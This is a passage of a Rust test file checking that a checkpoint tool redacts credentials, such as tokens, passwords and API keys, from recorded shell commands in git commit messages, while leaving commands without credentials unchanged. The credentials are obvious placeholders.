    ("shell: git clone https://ghp_lonetok@github.com/o/r.git", "ghp_lonetok"),
    ("shell: curl -H \"Authorization: Bearer abc.def.ghi\" https://x.example", "abc.def.ghi"),
    ("shell: curl -H 'x-api-key:k3yv4lue' https://x.example", "k3yv4lue"),
    ("shell: curl -H \"X-Api-Key: k3y2value\" https://x.example", "k3y2value"),
    ("shell: curl -H Authorization:Basic-dXNlcjpw https://x.example", "dXNlcjpw"),
    ("shell: mysql -uroot -pMyDbPass1 app", "MyDbPass1"),
    ("shell: mysqldump -u root -p'quoted pass' app", "quoted pass"),
    ("shell: psql --password=pgpass99 -h db", "pgpass99"),
    ("shell: PGPASSWORD=pgsecret7 psql -h db", "pgsecret7"),
    ("shell: MYSQL_PWD=mysqlpwd8 mysql app", "mysqlpwd8"),
    ("shell: curl -d '{\"user\":\"a\",\"password\":\"jsonpw1\"}' https://x.example", "jsonpw1"),
    ("shell: curl -d '{\"token\": \"jsontok2\", \"n\": 1}' https://x.example", "jsontok2"),
    ("shell: curl -d \"{\\\"client_secret\\\":\\\"esc4ped\\\"}\" https://x.example", "esc4ped"),
    ("shell: GITHUB_TOKEN=ghp_envtok npm publish", "ghp_envtok"),
    ("shell: export AWS_SECRET_ACCESS_KEY=awssec1 && aws s3 ls", "awssec1"),
    ("shell: OPENAI_API_KEY=\"sk-quoted value\" node x.js", "sk-quoted value"),
    ("shell: gh auth login --with-token --token tok_space_9", "tok_space_9"),
    ("shell: docker login --password=dockpw5 registry", "dockpw5"),
];

#[test]
fn an_automatic_checkpoint_never_persists_a_credential_from_the_command() {
    let repo = Repo::seeded();
    for (i, (command, secret)) in SECRET_COMMANDS.iter().enumerate() {
        repo.write("counter.txt", &i.to_string());
        let cp = checkpoint::create(repo.path(), "s", "Bash", command, 1_000 + i as u64).unwrap().unwrap();
        let message = repo.git(&["cat-file", "commit", &cp.commit_oid]);
        assert!(!message.contains(secret) && !cp.summary.contains(secret), "{secret} kept in {message}");
        assert!(cp.summary.contains("***"), "{}", cp.summary);
        let program = command.split_whitespace().skip(1).find(|w| w.chars().all(|c| c.is_ascii_lowercase())).unwrap();
        assert!(cp.summary.contains(program), "the command still reads as itself: {}", cp.summary);
    }
}

#[test]
fn redaction_leaves_commands_without_credentials_as_they_are() {
    for command in [
        "shell: git push -u origin main",
        "shell: sort -u names.txt",
        "shell: ssh -p 22 host.example",
        "shell: mysql -p app",
        "shell: curl https://example.com/path?q=1",
        "shell: cargo test -p ward-core",
        "shell: echo \"token count: 5\" > out.txt && git status",
        "Edit: src/main.rs",
    ] {
        assert_eq!(checkpoint::redact(command), command);
    }
}
